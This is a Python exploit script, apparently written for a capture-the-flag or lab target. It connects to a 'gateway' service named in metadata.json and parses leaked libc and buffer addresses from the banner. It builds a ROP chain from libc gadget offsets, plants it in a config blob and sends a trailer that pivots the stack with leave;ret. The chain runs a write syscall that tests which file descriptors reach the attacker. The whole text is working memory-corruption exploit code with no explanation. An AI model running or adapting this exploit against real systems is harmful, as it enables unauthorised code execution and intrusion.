import socket
import struct
import re
import json
import time

def get_target():
    with open('metadata.json') as f:
        d = json.load(f)
    entry = d.get('instance_info', {}).get('active_instance')
    parts = entry.split()
    return parts[1], int(parts[2])

def recv_until(s, delim):
    buf = b""
    while delim not in buf:
        chunk = s.recv(1)
        if not chunk: break
        buf += chunk
    return buf

def p64(val):
    return struct.pack('<Q', val)

def test_fd(fd):
    host, port = get_target()
    s = socket.socket()
    s.settimeout(3.0)
    s.connect((host, port))

    banner = recv_until(s, b'gateway> ').decode('latin1')
    m_sys = re.search(r'libc\.system @ (0x[0-9a-fA-F]+)', banner)
    m_blob = re.search(r'operator_blob @ (0x[0-9a-fA-F]+)', banner)

    system_addr = int(m_sys.group(1), 16)
    blob_addr = int(m_blob.group(1), 16)
    libc_base = system_addr - 0x50d70

    pop_rax = libc_base + 0x45eb0
    pop_rdi = libc_base + 0x2a3e5
    pop_rsi = libc_base + 0x2be51
    pop_rdx_rbx = libc_base + 0x904a9
    syscall_ret = libc_base + 0x91316
    leave_ret = libc_base + 0x4da83

    msg = f"HELLO_FD_{fd}\n".encode()
    msg_addr = blob_addr + 0x10

    blob_data = bytearray(512)
    blob_data[0x10:0x10+len(msg)] = msg

    fake_rbp = blob_addr + 0x40
    rop = [
        blob_addr + 0x180, # dummy rbp
        # sys_write(fd, msg_addr, len(msg))
        pop_rax, 1,
        pop_rdi, fd,
        pop_rsi, msg_addr,
        pop_rdx_rbx, len(msg), 0,
        syscall_ret,
        # sleep 1 second so we can receive
        pop_rax, 35, # sys_nanosleep or pause
        pop_rdi, 0,
        # loop: jmp $
        libc_base + 0x29139, # ret
    ]
    rop_bytes = b"".join(p64(x) for x in rop)
    blob_data[0x40:0x40+len(rop_bytes)] = rop_bytes

    s.sendall(b'config\n')
    recv_until(s, b'config> length (1..512): ')
    s.sendall(b'512\n')
    recv_until(s, b'raw bytes:\n')
    s.sendall(bytes(blob_data))
    recv_until(s, b'gateway> ')

    s.sendall(b'ping\n')
    recv_until(s, b'diagnostic message (line): ')
    s.sendall(b'probe\n')
    recv_until(s, b'send 24-byte diagnostic trailer:\n')

    trailer = p64(fake_rbp) + p64(leave_ret) + p64(0)
    s.sendall(trailer)

    recv_until(s, b'pipeline flushed.\n')

    time.sleep(0.2)
    try:
        res = s.recv(4096)
        print(f"FD {fd} RESULT: {repr(res)}")
    except Exception as e:
        print(f"FD {fd} exc: {e}")
    s.close()

for fd in [0, 1, 3, 4]:
    test_fd(fd)
